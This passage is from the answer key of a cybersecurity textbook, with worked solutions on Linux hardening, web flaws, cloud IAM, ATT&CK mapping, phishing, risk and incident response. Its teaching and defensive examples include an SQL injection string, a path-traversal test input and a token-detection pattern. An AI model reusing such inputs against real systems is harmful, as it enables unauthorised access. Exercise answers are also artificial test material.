**2.** `/etc/passwd` must be readable by all users so programs can map user IDs to names, which meant anyone could copy the password hashes stored there and crack them offline. Moving the hashes to `/etc/shadow`, readable only by root and the shadow group, prevents ordinary users from obtaining hashes to crack.

**3.** A setuid program runs with its owner’s privileges; if root owns it and it has a flaw (for example, it runs another program found through the user’s PATH, or overflows a buffer), a normal user can make it do things as root. An attacker who already has root may also plant a setuid copy of a shell as a backdoor. Monitoring: regularly list setuid files with `find / -perm -4000 -type f`, compare against a known-good baseline (or use file integrity monitoring), and alert on any new entry.

**4.** NX/DEP: the attacker reuses existing executable code instead of injecting new code (return-oriented programming). ASLR: the attacker needs an information leak to discover addresses, or tries repeatedly where crashes are cheap. Stack canaries: the attacker leaks the canary value or overwrites something other than the return address, such as a function pointer. Control-flow integrity: the attacker finds valid targets that still achieve their goal, or flaws in the CFI implementation. Combining them helps because the attacker must defeat all at once, usually needing several bugs (a leak plus a corruption), which raises the cost enormously.

**5.** First, any finding in the CISA KEV catalog on an internet-facing system, then KEV findings internally. Next, high-EPSS critical and high-severity findings on exposed systems, then on systems holding sensitive data. Then remaining critical and high CVSS findings on the regular patch cycle, then medium and low. Group findings by fix (one update may close hundreds of findings) and by owner, track exceptions with compensating controls, and verify fixes with a rescan.

**6.** This version extracts timestamps and computes, for each source, the first and last attempt and the largest number of failures in any 60-second span:

```python
import re, sys
from collections import defaultdict
from datetime import datetime

FAILED = re.compile(r"^(\w{3} +\d+ [\d:]{8}) .*Failed password for (?:invalid user )?\S+ from (\S+)")
times = defaultdict(list)
for line in open(sys.argv[1]):
    if m := FAILED.search(line):
        stamp, ip = m.groups()
        times[ip].append(datetime.strptime("2026 " + stamp, "%Y %b %d %H:%M:%S"))

for ip, ts in times.items():
    ts.sort()
    burst = max(sum(1 for u in ts if 0 <= (u - t).total_seconds() < 60) for t in ts)
    flag = "  <-- burst over 10/min" if burst > 10 else ""
    print(f"{ip:15} first {ts[0]:%H:%M:%S} last {ts[-1]:%H:%M:%S} max/min {burst}{flag}")
```

Run against the sample `auth.log` from Section 6.7:

```text
203.0.113.45    first 03:14:07 last 23:47:52 max/min 4
198.51.100.7    first 03:20:44 last 03:20:47 max/min 2
```

Neither source exceeds ten failures a minute in this small sample, so nothing is flagged. The year is added because syslog timestamps omit it.

**7.** Store both the hash and the permission bits for each file, and report permission changes separately:

```python
"""fim.py extended to record and compare file permissions as well as content."""
import hashlib, json, os, sys

def snapshot(root):
    result = {}
    for folder, _, files in os.walk(root):
        for name in files:
            path = os.path.join(folder, name)
            with open(path, "rb") as f:
                digest = hashlib.sha256(f.read()).hexdigest()
            result[os.path.relpath(path, root)] = {"sha256": digest,
                                                   "mode": oct(os.stat(path).st_mode & 0o7777)}
    return result

command, root, baseline_file = sys.argv[1:4]
if command == "baseline":
    json.dump(snapshot(root), open(baseline_file, "w"), indent=1)
    print("baseline saved")
else:
    old, new = json.load(open(baseline_file)), snapshot(root)
    for path in sorted(old.keys() | new.keys()):
        if path not in new:
            print("DELETED    ", path)
        elif path not in old:
            print("ADDED      ", path)
        else:
            if old[path]["sha256"] != new[path]["sha256"]:
                print("MODIFIED   ", path)
            if old[path]["mode"] != new[path]["mode"]:
                print("PERMISSIONS", path, old[path]["mode"], "->", new[path]["mode"])
    print("check complete")
```

Saved as `fim_perms.py` and tested:

```console
$ mkdir site; echo "<h1>hi</h1>" > site/index.html; chmod 644 site/index.html
$ python3 fim_perms.py baseline site b.json
baseline saved
$ chmod 777 site/index.html
$ python3 fim_perms.py check site b.json
PERMISSIONS index.html 0o644 -> 0o777
check complete
```

The mask `0o7777` also captures setuid, setgid and sticky bits, so a newly setuid file (exercise 3) is reported too.

**8.** Ransomware running with the rights of any server, or of an administrator account, can encrypt or delete everything on a share that every server can write to, so the backups die with the systems. A 3-2-1-1-0 design: three copies (production plus two backups), on two kinds of storage (for example, a backup appliance and cloud object storage), one copy off-site in the cloud, one copy immutable using object lock or a write-once retention policy so not even an administrator can delete it during the retention period, managed with separate credentials and MFA outside the main directory, and zero errors verified by regular automated restore tests.

### Chapter 7

**1.** Everything in the browser, including hidden fields, can be changed by the user with developer tools or an intercepting proxy. If the server charges the price the browser sends, an attacker can change it to 0.01. The server must look up the price from its own database using the product ID, and validate quantities and discounts itself.

**2.** Add a role check so administrators bypass the ownership test while customers do not:

```python
INVOICES = {1001: {"owner": "ana", "total": "42.00"}, 1002: {"owner": "ben", "total": "1,250.00"}}
ROLES = {"ana": "customer", "ben": "customer", "rosa": "admin"}

def get_invoice(current_user, invoice_id):
    if current_user is None:
        raise PermissionError("login required")
    invoice = INVOICES.get(invoice_id)
    is_admin = ROLES.get(current_user) == "admin"
    if invoice is None or (not is_admin and invoice["owner"] != current_user):
        raise PermissionError("not found")
    return invoice

print("rosa (admin) 1002:", get_invoice("rosa", 1002))
print("ana 1001:", get_invoice("ana", 1001))
try:
    get_invoice("ana", 1002)
except PermissionError as e:
    print("ana 1002:", e)
```

Output:

```text
rosa (admin) 1002: {'owner': 'ben', 'total': '1,250.00'}
ana 1001: {'owner': 'ana', 'total': '42.00'}
ana 1002: not found
```

In a real system, administrator access to customer data should also be logged (accounting).

**3.** The attack string `nobody' OR role='admin` produces the query `SELECT name, role FROM users WHERE name = 'nobody' OR role='admin'`, which returned only `[('rosa', 'admin')]` when run against the same table. The safe version sends the whole string as a single data value for the `name` parameter, so the database looks for a user literally named `nobody' OR role='admin` and finds none. No change to the input can alter the query’s structure, because the structure was fixed before the data arrived.

**4.** Parameters can only stand in for data values, not for identifiers such as column or table names or keywords such as `ASC` and `DESC`. The program should map allowed user choices to fixed strings it controls, for example `{"date": "order_date", "total": "order_total"}`, and reject anything not in the map, then build the `ORDER BY` from the mapped value.

**5.** (a) Stored XSS: the payload is saved and served to every viewer. (b) Reflected XSS: the search term from the request is echoed in the response. (c) DOM-based XSS: the browser’s own JavaScript moves untrusted data into the page.

**6.** With `SameSite=Lax` or `Strict`, the browser does not attach the session cookie to cross-site requests such as a hidden form submitted from a malicious site (Lax still sends it on top-level GET navigations), so the forged request arrives unauthenticated and fails. Changing state with GET is still bad because Lax cookies are sent on top-level GET navigation, links can be triggered in many ways (image tags, prefetching, crawlers), GET requests end up in logs and browser history, and HTTP semantics say GET must be safe to repeat.

**7.** In DNS rebinding, the attacker controls a domain whose DNS server answers with a public address (passing the check) and then, moments later, with a private address such as 169.254.169.254 when the application actually connects, because the application resolves the name twice. Fix it by resolving once, validating every resolved address, and then connecting to that exact validated IP address (setting the HTTP Host header to the original name), refusing redirects or validating each redirect target the same way, and running the fetcher in a network segment with no route to internal or metadata addresses.

**8.** An allowlist that permits only expected characters and one optional extension:

```python
import os, re

BASE = os.path.realpath("uploads")
ALLOWED = re.compile(r"[A-Za-z0-9_-]+(\.[A-Za-z0-9]+)?")      # letters, digits, - and _, one dot

def safe_name(filename: str) -> str:
    if not ALLOWED.fullmatch(filename):
        raise PermissionError(f"rejected: {filename!r}")
    return os.path.join(BASE, filename)

for name in ["menu.pdf", "../../etc/passwd", "report.final.pdf", "photo 1.jpg", "a\x00.txt", "notes"]:
    try:
        print(f"{name!r:22} ok -> {os.path.basename(safe_name(name))}")
    except PermissionError as e:
        print(f"{name!r:22} {e}")
```

Output:

```text
'menu.pdf'             ok -> menu.pdf
'../../etc/passwd'     rejected: '../../etc/passwd'
'report.final.pdf'     rejected: 'report.final.pdf'
'photo 1.jpg'          rejected: 'photo 1.jpg'
'a\x00.txt'            rejected: 'a\x00.txt'
'notes'                ok -> notes
```

An allowlist is stronger because it defines exactly what is acceptable, so unanticipated tricks (null bytes, Unicode look-alikes, alternative separators, encoded dots) are rejected automatically; a blocklist must anticipate every bad pattern and fails open on anything it forgot. Combining it with the `realpath` check from Section 7.8 adds defence in depth.

**9.** Running `headers_server.py` and `curl -sI http://127.0.0.1:8000/` shows the headers listed in Section 7.10. A suitable policy:

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; img-src 'self' https://images.bakery.example; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
```

`script-src 'self'` allows scripts only from the site’s own origin, with no inline scripts; `img-src` adds the image host; `object-src 'none'` blocks plugins, and `base-uri` stops attackers changing the base URL for relative links.

**10.** With an SBOM for every product and SCA scanning, the company can search for the vulnerable library and version and know within minutes which applications, containers and devices contain it, including indirect dependencies, then prioritise patching the exposed ones and tell customers accurately whether they are affected. Without them, teams must manually search source code, build files and running systems, often missing copies bundled inside other software, which takes days or weeks while attackers are already scanning.

### Chapter 8

**1.** (a) Customer, for IaaS virtual machines. (b) Customer: configuration and data are always the customer’s. (c) Provider: physical infrastructure. (d) Customer: SaaS sharing settings and user behaviour are the customer’s responsibility.

**2.** Temporary credentials expire automatically (often within an hour), are issued on demand to a specific workload, and never need to be stored in code or configuration, so a leak has a short useful life and there is nothing long-lived to steal. Long-lived access keys work until someone revokes them and are easily copied into code, laptops and logs. Roles suit cloud workloads such as virtual machines, functions and CI pipelines (via workload identity federation); long-lived keys are sometimes unavoidable for legacy on-premises systems or third-party tools that cannot assume roles, and then they need tight scoping, secure storage and regular rotation.

**3.** The policy, saved as `reports_policy.json`:

```text
{"Version": "2012-10-17", "Statement": [
  {"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::bakery-analytics/reports/*"}
]}
```

`python3 policy_lint.py reports_policy.json` printed `0 finding(s)`. If the function also needs to list the folder, add `s3:ListBucket` on the bucket ARN with a condition restricting the `s3:prefix` to `reports/`.

**4.** Add a check inside the loop, before the resource check:

```python
        if any(a in ("iam:PassRole", "iam:*") for a in actions):
            yield i, "can manage or hand out permissions (" + ", ".join(a for a in actions if a.startswith("iam:")) + ")"
```

Tested on a policy allowing `iam:PassRole` and `ec2:RunInstances`, it printed `statement 0: can manage or hand out permissions (iam:PassRole)` and `1 finding(s)`. Permissions over permissions are dangerous because they enable privilege escalation: an identity that can create policies, attach them, or pass a powerful role to a new server or function it launches can grant itself, or acquire, far more access than it was given.

**5.** Add to the `PATTERNS` dictionary:

```python
    "Slack token": re.compile(r"\bxox[bp]-[A-Za-z0-9-]{10,}\b"),
```

A test file `slackrepo/bot.py` containing `SLACK = "xoxb-EXAMPLE-NOT-A-REAL-TOKEN"` produced `slackrepo/bot.py:1: Slack token` and `1 possible secret(s) found`. Pattern scanners produce false positives because some legitimate strings match the pattern (test fixtures, documentation examples, random identifiers), and the generic rule flags any long quoted value assigned to a variable with a suggestive name. Production scanners reduce noise with entropy checks, allowlists and live validation against the issuing service.

**6.** In order: (1) revoke or deactivate the key immediately, since deleting the commit does not remove it from history and bots harvest public repositories within minutes; (2) review cloud audit logs for any use of the key since the commit, and investigate anything unexpected, such as new resources, users or data access; (3) create a replacement only if still needed, preferably moving to roles or short-lived credentials; (4) remove the secret from the repository history if appropriate and rotate any other secrets in the same file; (5) add pre-commit secret scanning and repository scanning to prevent recurrence; (6) record the incident and lessons learned.

**7.** Run `docker run --rm bakery-app:1.0 apk add curl` and the same command with the hardening flags. Both printed `ERROR: Unable to lock database: Permission denied` and `ERROR: Failed to open apk database: Permission denied`. In the default mode the container runs as the unprivileged `appuser`, and only root can write the package database and system directories. The hardened mode adds a second barrier, the read-only root filesystem, so even a root process could not install anything. With `--user 0` and no read-only flag, the package manager could write to the filesystem; in the test sandbox it then stopped only because it had no package index downloaded, and with network access to the repository the installation would succeed. That is exactly the freedom an attacker with code execution wants, and exactly what the defaults deny.

**8.** (1) Pods can talk to every other pod by default; fix with default-deny network policies. (2) Containers may run as root or privileged unless restricted; fix by enforcing the restricted pod security standard. (3) Service accounts get tokens mounted automatically and are often bound to broad roles; fix with `automountServiceAccountToken: false` where not needed and least-privilege RBAC. Also: secrets are only base64-encoded unless encryption at rest is enabled, and the API server should not be publicly exposed.

### Chapter 9

**1.** (a) Kill chain: weaponisation (preparing infrastructure); ATT&CK: Resource Development. (b) Exploitation; Execution (User Execution). (c) Installation; Persistence (scheduled task). (d) Actions on objectives; Exfiltration (with compression often counted under Collection). (e) Actions on objectives (the kill chain has no separate stage for this); Discovery.

**2.** The attacker logs in with a valid password, so there is no weaponisation or delivery of malware, no exploitation and no installation; the kill chain’s middle stages simply do not apply. And everything the attacker then does in the cloud account (listing resources, creating keys, copying data) is squashed into “actions on objectives”. ATT&CK covers it naturally: Valid Accounts (cloud accounts) for Initial Access and Persistence, Discovery techniques for cloud resources, account manipulation for Persistence, and Exfiltration techniques, each with platform-specific detail for IaaS and SaaS.

**3.** A hash identifies one exact file; the attacker recompiles or changes a byte and the block is useless within minutes. Detecting the behaviour of reading credential memory catches every tool and every variant that does it, including unknown ones, so to evade it the attacker must abandon the technique itself, which is the top of the Pyramid of Pain and costs them far more.

**4.** On the ATT&CK site in December 2026, T1078 Valid Accounts is listed under four tactics: Initial Access, Persistence, Privilege Escalation and Stealth. One technique serves several tactics because the same action achieves different goals depending on context: logging in with stolen credentials can be how an attacker first gets in, how they keep access after malware is removed, how they gain higher privileges (if the account is an administrator), and how they blend in with normal activity.

**5.** This version reuses `TACTICS` and `EVENTS` from `timeline.py`:

```python
from collections import Counter
exec(open("../ch9/timeline.py").read().split("fmt =")[0])     # reuse TACTICS and EVENTS

counts = Counter(e[1] for e in EVENTS)
for tactic in TACTICS:
    if counts[tactic]:
        print(f"{tactic:20} {counts[tactic]}")

print("\nControls in the order they would have acted:")
seen = []
for when, tactic, technique, what, control in EVENTS:          # EVENTS is already in time order
    if control not in seen:
        seen.append(control)
        print(f"  {when}  {control}")
```

Output:

```text
Initial Access       1
Execution            2
Persistence          1
Privilege Escalation 1
Defense Impairment   1
Credential Access    1
Discovery            1
Lateral Movement     1
Command and Control  1
Exfiltration         1
Impact               2

Controls in the order they would have acted:
  2026-03-02 09:12  Email filtering, user reporting
  2026-03-02 09:14  Application allowlisting
  2026-03-02 09:15  EDR behaviour rule
  2026-03-02 09:16  EDR, autorun monitoring
  2026-03-02 09:20  DNS and proxy monitoring
  2026-03-04 22:40  Alert on directory enumeration
  2026-03-04 23:05  Credential Guard, EDR
  2026-03-05 01:10  Separate admin accounts, MFA
  2026-03-05 01:30  Segmentation, admin tiering
  2026-03-07 02:00  Egress monitoring, DLP
  2026-03-08 03:00  Tamper protection, alert on agent loss
  2026-03-08 03:10  Immutable, offline backups
  2026-03-08 03:15  Backups and recovery plan
```

The counts follow the order of `TACTICS`, so they read in matrix order rather than alphabetically.

**6.** The phishing email, execution, persistence and command and control would all succeed, and discovery and credential dumping too, since none of the three controls acts there. The stolen admin credential would fail at login because MFA is required, forcing the attacker to find another route; if they found one (for example a server admin session without MFA) they could reach file servers, but the 80 GB upload at 2 a.m. would trigger the egress monitoring alert, giving the firm about a day’s warning before encryption. If encryption still happened, the immutable backups would survive, so the firm could restore without paying, though the stolen data might still be used for extortion. Three well-chosen controls turn a catastrophe into a serious but survivable incident.

**7.** Attackers rarely skip steps entirely; if the timeline shows no Collection, the attacker almost certainly gathered files somewhere, but nothing recorded file access on the servers. Missing events usually mean missing logs, short retention, or logs the attacker deleted. Improvements: enable file-access auditing (or EDR file telemetry) on file servers holding sensitive data, and forward all endpoint, server and identity logs to a central SIEM with retention of at least a year, out of reach of domain administrators.

**8.** Examples: staff names and roles on the website (reduce detail, use role-based contact addresses); email address format, inferable from public addresses (accept it but rely on MFA and filtering); the technologies in use, from job adverts (describe skills generically); photos showing badges or screens on social media (a photography policy); subdomains in certificate transparency logs revealing test systems (decommission or protect them).

### Chapter 10

**1.** Authority: “This is the university IT team; confirm your password to keep your account” (habit: IT never asks for passwords; check through the official portal). Urgency: “Your student loan payment fails tonight unless you update your bank details” (habit: log in through the official site, never a link). Fear: “Your exam results are withheld pending a fine” (habit: verify with the registry). Social proof: “500 students in your course have already claimed this grant” (habit: check the university’s own announcements). Liking: a friendly message from a classmate’s hijacked account asking you to vote via a link (habit: confirm with the friend another way). Reciprocity: “Free textbook download, just log in with your university account” (habit: never enter credentials on unfamiliar sites; use a password manager, which will not autofill on a fake domain).

**2.** SPF checks that the sending server’s address is authorised by the domain in the envelope sender. DKIM checks a cryptographic signature from the signing domain, proving the message was not altered. DMARC requires that the domain passing SPF or DKIM aligns with the visible From domain, and states what to do on failure. A look-alike domain passes all three because the attacker owns it and can publish valid SPF, DKIM and DMARC records for it; the checks prove the message really came from `rosas-bakery-invoices.example`, not that this domain is the one you trust.

**3.** Changing the Return-Path and SPF domain to `rosasbakery.example`, setting DKIM and DMARC to pass, and removing Reply-To left only two flags:

```text
Subject: URGENT - supplier payment needed today
 - pressure language: urgent, today, overdue, before 5pm, keep this between us, changed banks, can't talk
 - link shows portal.rosasbakery.example but goes to rosasbakery-payments.example
Risk score: 2 red flags
```

A compromised genuine account passes every authentication check, because the message really does come from Rosa’s account. Only content signals remain, and a careful attacker could remove those too (a calm tone, no link, just a request). Technical checks cannot reliably catch BEC from a compromised account; process controls, such as call-back verification of payment changes, can.

**4.** A separate check that can be merged into `phish_check.py`:

```python
"""Addition to phish_check.py: flag risky attachment types."""
import sys
from email import policy
from email.parser import BytesParser

RISKY = {".iso", ".img", ".html", ".htm", ".js", ".exe", ".scr", ".lnk", ".vbs", ".hta", ".one"}
msg = BytesParser(policy=policy.default).parsebytes(open(sys.argv[1], "rb").read())
for part in msg.iter_attachments():
    name = part.get_filename() or ""
    ext = name[name.rfind("."):].lower() if "." in name else ""
    if ext in RISKY:
        print(f"risky attachment: {name}")
```

A test message built with Python’s `email` library, with attachments `Invoice_2291.html` and `menu.pdf`, produced `risky attachment: Invoice_2291.html`. HTML attachments are a common phishing technique because they can contain a complete fake login page that opens locally, bypassing link scanners.

**5.** (a) Infostealer delivered as a trojan. (b) Worm. (c) Wiper disguised as ransomware, as with NotPetya.

**6.** Backups let a victim restore encrypted data without paying, but double extortion adds a second threat: publishing the stolen data. Backups do nothing about that. Additional controls: detecting and blocking large outbound transfers (egress monitoring, DLP), encrypting sensitive data at rest with keys the attacker cannot easily reach, minimising the sensitive data kept at all, segmenting so attackers cannot reach the most sensitive stores, and early detection so the attacker is removed before exfiltration.

**7.** Password spraying tries a few common passwords against many accounts; logs show one source (or a set of sources) failing once or twice for each of many different usernames, slowly, staying under lockout thresholds. Credential stuffing replays specific username and password pairs from breaches; logs show huge volumes of attempts, each username tried with one specific password, often from many rotating addresses, with a small success rate on accounts that reused passwords.

**8.** The attacker sends small requests to open servers (such as DNS or NTP) with the source address forged to be the victim’s. The servers send their larger replies to the victim, multiplying the attacker’s bandwidth by the amplification factor and hiding the attacker’s real address. Ingress filtering (BCP 38) means networks drop outgoing packets whose source address could not legitimately come from inside them, so forged source addresses never reach the internet; without spoofing, reflection and amplification are impossible.

**9.** Example procedure: (1) No payment or change of bank details is ever made on the strength of a call, video call, email or message alone, whoever it appears to come from. (2) Any such request is confirmed by calling the requester back on a number from the company directory, not one supplied in the request. (3) Payments above a set amount need approval from two people through the payment system. (4) Requests for secrecy or extreme urgency are treated as warning signs and reported to security. (5) Staff are explicitly told they will never be criticised for following this procedure, even if the request turns out to be genuine. Because verification uses an independent channel, the quality of the deepfake is irrelevant.

**10.** Prompt injection in customer messages instructing the agent to issue a refund: control with hard limits enforced outside the model (refunds only for real orders, below a set amount, matching the account) and human approval above a threshold. Data poisoning or manipulation of the knowledge base it retrieves policies from: control access to that content, review changes, and track provenance. Abuse of its API credentials or excessive permissions to reach other systems: give the agent least-privilege, scoped credentials and log every action for review.

### Chapter 11

**1.** Inherent risk is the level before any controls; residual risk is what remains after controls are applied. A business leader should accept residual risk because the decision weighs security against business goals, cost and opportunity, which is a business judgement; the security team advises on the size of the risk and options to reduce it, but the person accountable for the business outcome must own the decision.

**2.** Adding risks is a matter of new tuples in `RISKS`. A 5 by 5 matrix of the inherent scores:

```python
exec(open("../ch11/risk_register.py").read().split("def band")[0])   # reuse RISKS
grid = [[0] * 5 for _ in range(5)]
for name, l, i, *_ in RISKS:
    grid[l - 1][i - 1] += 1
print("Likelihood (rows) x impact (columns), inherent risk counts")
print("      " + "  ".join(f"I{i}" for i in range(1, 6)))
for l in range(5, 0, -1):
    print(f"  L{l}  " + "   ".join(str(grid[l - 1][i - 1]) if grid[l - 1][i - 1] else "." for i in range(1, 6)))
```

Output for the six original risks:

```text
Likelihood (rows) x impact (columns), inherent risk counts
      I1  I2  I3  I4  I5
  L5  .   .   .   1   .
  L4  .   .   .   1   1
  L3  .   .   1   .   .
  L2  .   .   1   1   .
  L1  .   .   .   .   .
```

High risks cluster in the top-right corner, which is where attention should go first.

**3.** Before: SLE $150,000 × ARO 2 = ALE $300,000 a year. After: SLE $2,000 × ARO 2 = ALE $4,000 a year (theft is just as likely, but each theft costs only the hardware and handling). Encryption is worth up to $296,000 a year, far more than it costs, which is why disk encryption is universal advice.

**4.** (a) Transfer, since the payment provider handles card data and much of the compliance burden. (b) Avoid. (c) Mitigate. (d) Accept, with a compensating control (isolation) and a time limit.

**5.** Govern: the head teacher and governors approve a security policy and assign responsibility. Identify: keep an inventory of devices, accounts and systems holding student data. Protect: MFA for staff accounts, automatic updates, backups. Detect: monitor sign-in alerts from the email platform and EDR alerts. Respond: an incident plan with contacts for the IT provider, local authority and data protection regulator. Recover: tested restores of the student information system and a communication plan for parents.

**6.** Certification shows that an organisation runs a management system: it identified risks, chose controls, documents them and reviews them, as checked by sampling at audit time. It does not guarantee every control works everywhere all the time, that the risk assessment was ambitious enough, or that new threats are covered; attackers need only one gap, and audits sample. Breaches also come from accepted risks, third parties and novel attacks.

**7.** GDPR (or UK GDPR), since customer personal data is involved: notify the supervisory authority within 72 hours of becoming aware if the breach is likely to result in a risk to people, and notify affected individuals without undue delay if the risk is high. PCI DSS applies if card data was involved, with obligations to the card brands and acquiring bank. NIS2 may apply if the retailer falls into a covered sector and size category; online marketplaces are among the digital providers covered, and NIS2 requires an early warning within 24 hours. Consumer protection and national laws may add further duties, and the retailer should involve its legal advisers and insurer immediately.

**8.** Example answers. (a) Hospital pharmacy: RTO about 1 hour (medication dispensing affects patient safety; manual fallback for minutes only), RPO near zero (lost prescriptions are dangerous), achieved with replication. (b) Payroll: RTO about 2 to 3 days, depending on the pay cycle, RPO 24 hours (a day’s changes can be re-entered). (c) Intranet: RTO about 1 week, RPO about 1 week (inconvenient but not critical). Justify with the business impact of downtime and data loss.

### Chapter 12

**1.** Microsoft 365 / identity sign-in logs (account takeover, password spraying); Microsoft 365 audit logs for mail and files (mass downloads, forwarding rules); EDR on laptops (malware, credential dumping); cloud audit logs for the web application’s platform (key creation, policy changes); web application and web server logs (injection attempts, unusual errors); DNS or secure web gateway logs (command-and-control beacons, connections to malicious domains).

**2.** A SIEM collects, normalises, stores and searches logs and runs detection rules to generate alerts. A SOAR platform takes actions: it runs playbooks that automate investigation and response steps, often triggered by SIEM alerts. Example playbook for a suspected phishing report: extract URLs and attachments, check them against threat intelligence and a sandbox, search for the same message in other mailboxes, delete it everywhere if malicious, block the sender domain, and open a ticket for an analyst to review any users who clicked.

**3.** This version takes the threshold and window as arguments and adds a rule for one account failing from many addresses:

```python
"""detect_spray.py with configurable thresholds and a second rule for distributed guessing."""
import argparse, json
from collections import defaultdict
from datetime import datetime, timedelta

p = argparse.ArgumentParser()
p.add_argument("logfile")
p.add_argument("--threshold", type=int, default=4)
p.add_argument("--window", type=int, default=5, help="minutes")
args = p.parse_args()
WINDOW, THRESHOLD = timedelta(minutes=args.window), args.threshold

events = [json.loads(line) for line in open(args.logfile)]
for e in events:
    e["time"] = datetime.fromisoformat(e["time"].replace("Z", "+00:00"))

by_ip, by_user = defaultdict(list), defaultdict(list)
for e in sorted(events, key=lambda e: e["time"]):
    if e["event"] != "login_failed":
        continue
    by_ip[e["src_ip"]].append((e["time"], e["user"]))
    by_user[e["user"]].append((e["time"], e["src_ip"]))
    users = {u for t, u in by_ip[e["src_ip"]] if e["time"] - t <= WINDOW}
    if len(users) == THRESHOLD:
        print(f"SPRAY: {e['src_ip']} failed for {THRESHOLD} accounts within {args.window} min")
    ips = {ip for t, ip in by_user[e["user"]] if e["time"] - t <= timedelta(minutes=10)}
    if len(ips) == 4:
        print(f"DISTRIBUTED GUESSING: {e['user']} failed from 4 addresses within 10 min")
```

Against the chapter’s `events.jsonl` with `--threshold 3`, it printed `SPRAY: 198.51.100.23 failed for 3 accounts within 5 min`. A second test file with four failures for `rosa` from four different addresses in three minutes printed `DISTRIBUTED GUESSING: rosa failed from 4 addresses within 10 min`. The new rule detects a targeted brute-force or credential-stuffing attack on one account spread across a botnet or proxy network to avoid per-address limits.

**4.** Indicator matches look for exact known-bad artefacts, so almost every match is genuinely bad, but they miss anything new. Behavioural detections look for patterns that attackers share with legitimate activity (administrators also run PowerShell and query the directory), so they inevitably fire on some benign events. Detection engineers manage this by testing rules against real data before deployment, adding context and exclusions for known-good activity, combining several weak signals into one stronger alert, assigning severity carefully, and measuring and tuning false-positive rates continuously.

**5.** Preparation: buying an EDR product. Detection and analysis: confirming an alert is a real intrusion. Containment: isolating an infected laptop. Recovery: restoring a server from backup. Post-incident: writing the lessons-learned report.

**6.** Scenario: at 11 p.m. on Friday the on-call engineer sees ransom notes on file servers. Questions: Who has authority to take systems offline, and how do we reach them tonight if email and chat are encrypted? Which systems do we isolate first, and how do we preserve evidence? Who do we call: insurer, incident response firm, legal adviser, police, regulator, and within what deadlines? Are our backups intact and when did we last test a full restore? What do we tell staff and customers, and who approves the message? Do we have a position on paying a ransom?

**7.** A penetration test examines a defined scope (an application, a network) for as many exploitable weaknesses as possible in a short period, usually with defenders aware; it suits new systems, compliance requirements and periodic assurance. A red team exercise emulates a specific realistic adversary pursuing a goal (for example, reaching payroll data) across people, processes and technology over a longer period, usually without most defenders knowing; it tests detection and response, and suits mature organisations that have already fixed basic vulnerabilities.

### Chapter 13

**1.** Example: “My most important assets are my email account, my bank account and my photos. The most likely threats are phishing and scam calls, reused passwords leaked in breaches, and losing my phone. My top defences are a password manager with passkeys on email and banking, automatic updates with cloud backup, and a rule to call back on known numbers before acting on any urgent request.”

**2.** Answers are personal. A good audit records the MFA method (ideally a passkey or security key, with SMS replaced where possible), checks recovery email and phone are current and yours, removes connected apps you do not recognise or no longer use, and deletes any forwarding or filter rules you did not create, because attackers use these to keep access after a password change.

**3.** Signs: you were not expecting a delivery; the message creates urgency (a fee or redelivery deadline); the link uses a domain that is not the carrier’s real one, or a URL shortener; it asks for payment or card details for a small fee. Instead, open the carrier’s official app or type its website address yourself and enter the tracking number from your original order.

**4.** This is almost certainly a scam: the “fraud team” is the fraudster, and the code is a one-time passcode for a login, payment or new device they are trying to authorise on your account. Banks never ask you to read out such codes. Hang up, do not share the code, then call your bank using the number on your card or in its app to report the call and check your account.

**5.** A good plan fits on a page: who leads (named person and deputy) and how to reach them by phone if email is down; contacts for the IT provider, bank, insurer, police fraud reporting and the data protection regulator; first steps for common incidents (suspicious email clicked, account compromised, laptop lost, ransomware, payment fraud); where backups are and who can restore them; how to record what happened; and who communicates with donors and beneficiaries.

**6.** Answers depend on the organisation. Typical high-priority gaps are missing MFA, no payment verification rule, untested or deletable backups, shared accounts, and staff using personal accounts for business files; prioritise by how likely and damaging each is, as in Chapter 11.

**7.** “Reusing passwords means one leaked password unlocks many of your accounts, and that is how most account takeovers happen. A password manager gives every site a different strong password, so a breach of one site cannot spread, and it refuses to fill passwords into fake look-alike sites. You protect the manager itself with one strong passphrase and MFA, which is far easier than remembering dozens of passwords.”

### Chapter 14

**1.** Example for a SOC analyst: uses networking (Chapter 3), log analysis (Section 6.7) and ATT&CK (Chapter 9); likely needs to develop SIEM query skills. For a cloud security engineer: uses cloud IAM (Chapter 8), cryptography (Chapter 4) and threat modelling (Chapter 2); likely needs to develop infrastructure-as-code skills.

**2.** Answers vary. A typical advert asks for networking fundamentals (Chapter 3), operating systems (Chapter 6), familiarity with SIEM and EDR (Chapters 6 and 12), knowledge of common attacks and frameworks (Chapters 9 to 11), scripting (examples throughout), and communication skills; certifications such as Security+ are often listed.

**3.** Authorisation turns an otherwise criminal act into a legitimate service; without it, testing is unauthorised access under computer misuse laws, whatever your intentions. It must come from someone with authority over the systems being tested. An employee cannot authorise testing of their employer’s cloud provider’s underlying infrastructure, a SaaS application the company uses, or a shared hosting platform, because those systems belong to someone else; providers publish their own testing policies that must be followed.

**4.** Stop immediately. Do not change the number again to see more orders, do not download, keep or share any data you saw, and do not try other attacks to confirm the issue. Note what you did and when. Report it to the company through its vulnerability disclosure channel or `security.txt` contact, or its customer service if there is no channel, describing the issue clearly and minimally. If there is no response after a reasonable time, seek advice (for example from a national CERT) rather than publishing.

**5.** Answers vary by organisation. A typical `security.txt` lists a contact address or web form for vulnerability reports, an expiry date, a link to the organisation’s disclosure policy, preferred languages, an encryption key for sensitive reports, and sometimes acknowledgements or hiring pages.

**6.** Answers vary. For example, on being asked to sign off an unacceptable risk: one side argues the business has the right to accept risk and the security professional’s job is to advise, not decide; the other argues that if the risk endangers customers or breaks the law, signing implies endorsement. A good resolution documents the advice clearly, escalates to the risk owner and, if necessary, higher, refuses to misrepresent the risk, and uses legal or whistleblowing routes only where the law or serious harm is involved.

**7.** Answers are personal; a good plan, like Section 14.9, has concrete monthly goals, a mix of study, practice and certification, real-world experience, and visible evidence such as write-ups and projects.

## Appendix B: Glossary

**AAA** — Authentication, authorisation and accounting: proving who you are, deciding what you may do, and recording what you did.

**ABAC** — Attribute-based access control: access decisions computed from attributes of the user, resource, action and context.

**AEAD** — Authenticated encryption with associated data, such as AES-GCM or ChaCha20-Poly1305: encryption that also detects tampering.

**AES** — Advanced Encryption Standard, the dominant symmetric block cipher (128-bit blocks, 128/192/256-bit keys).

**ALE** — Annualised loss expectancy: single loss expectancy multiplied by annual rate of occurrence.

**APT** — Advanced persistent threat: a well-resourced, patient attacker, usually state-linked.

